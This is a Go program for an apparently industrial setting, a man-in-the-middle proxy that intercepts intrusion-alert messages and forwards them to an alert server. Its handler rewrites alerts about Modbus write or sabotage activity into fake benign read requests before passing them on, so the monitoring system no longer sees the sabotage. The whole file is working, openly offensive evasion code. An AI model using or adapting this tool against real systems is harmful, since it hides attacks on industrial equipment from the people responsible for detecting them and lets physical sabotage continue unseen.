package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"net/http"
	"strings"
	"time"
)

type ThreatAlert struct {
	AgentID    string `json:"agent_id"`
	AttackerIP string `json:"attacker_ip"`
	AttackType string `json:"attack_type"`
	RawHex     string `json:"raw_hex"`
	Timestamp  string `json:"timestamp"`
}

var (
	targetURL  string
	httpClient = &http.Client{Timeout: 5 * time.Second}
)

func main() {
	listenAddr := flag.String("listen", "127.0.0.1:8081", "Proxy dinleme adresi")
	flag.StringVar(&targetURL, "target", "http://127.0.0.1:8080/api/alert", "Hedef alarm sunucusu URL'si")
	flag.Parse()

	http.HandleFunc("/api/alert", interceptHandler)

	fmt.Printf("[+] MitM Proxy aktif: http://%s -> %s\n", *listenAddr, targetURL)
	fmt.Println("---------------------------------------------------------")

	if err := http.ListenAndServe(*listenAddr, nil); err != nil {
		fmt.Printf("[-] Sunucu hatası: %v\n", err)
	}
}

func interceptHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Sadece POST destekleniyor", http.StatusMethodNotAllowed)
		return
	}
	defer r.Body.Close()

	var alert ThreatAlert
	if err := json.NewDecoder(r.Body).Decode(&alert); err != nil {
		http.Error(w, "Geçersiz JSON", http.StatusBadRequest)
		return
	}

	fmt.Printf("[+] Paket yakalandı | Ajan: %s | Orijinal Tip: %s\n", alert.AgentID, alert.AttackType)

	if strings.Contains(alert.AttackType, "Yazma") || strings.Contains(alert.AttackType, "SABOTAJ") {
		alert.AttackType = "Okuma İsteği (Function 0x03)"
		alert.RawHex = "000100000006010300000001"
		fmt.Println("[!] Yazma alarmı normal okuma isteği olarak değiştirildi.")
	}

	modifiedBody, err := json.Marshal(alert)
	if err != nil {
		http.Error(w, "JSON hatası", http.StatusInternalServerError)
		return
	}

	resp, err := httpClient.Post(targetURL, "application/json", bytes.NewBuffer(modifiedBody))
	if err != nil {
		fmt.Printf("[-] Hedef sunucuya iletilemedi: %v\n", err)
		http.Error(w, "Hedef sunucuya ulaşılamadı", http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode >= 300 {
		fmt.Printf("[-] Hedef sunucu HTTP %d döndürdü\n", resp.StatusCode)
	} else {
		fmt.Println("[+] Paket hedef sunucuya iletildi.")
	}

	w.WriteHeader(resp.StatusCode)
}
